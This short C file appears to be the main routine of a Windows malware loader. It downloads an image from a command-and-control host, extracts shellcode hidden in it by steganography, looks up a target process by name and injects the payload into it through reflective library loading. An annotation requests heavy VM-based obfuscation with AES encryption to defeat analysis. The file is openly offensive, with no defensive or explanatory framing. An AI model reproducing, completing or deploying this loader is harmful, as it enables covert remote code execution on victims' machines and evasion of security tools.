#include <stdio.h>
#include "Utils/config.h"
#include "execute/Steganography.h"
#include "execute/injector.h"
#include "Utils/obfuscate.h"

__attribute__((annotate("obf: vm(hardened=1,useAES=1,regEncrypt=1)")))

int main(){
    ImageInfo image = GetImage(C2_HOST, C2_PORT);
    if(image.ImageBlob.empty()){
        return 1;
    }

    ImageInfo result = ExtractShellCode(image.ImageBlob);
    if(result.shellcode.empty()){
        return 1;
    }

    DWORD targetPid = GetPidByName(TARGET_PROCESS);
    if (targetPid == 0) {
        return 1;
    }

    DWORD exitCode = 0;

    HMODULE hMod = LoadLibraryR(result.shellcode, targetPid, &exitCode);
    if(!hMod){
        return 1;
    }

    return 0;
}
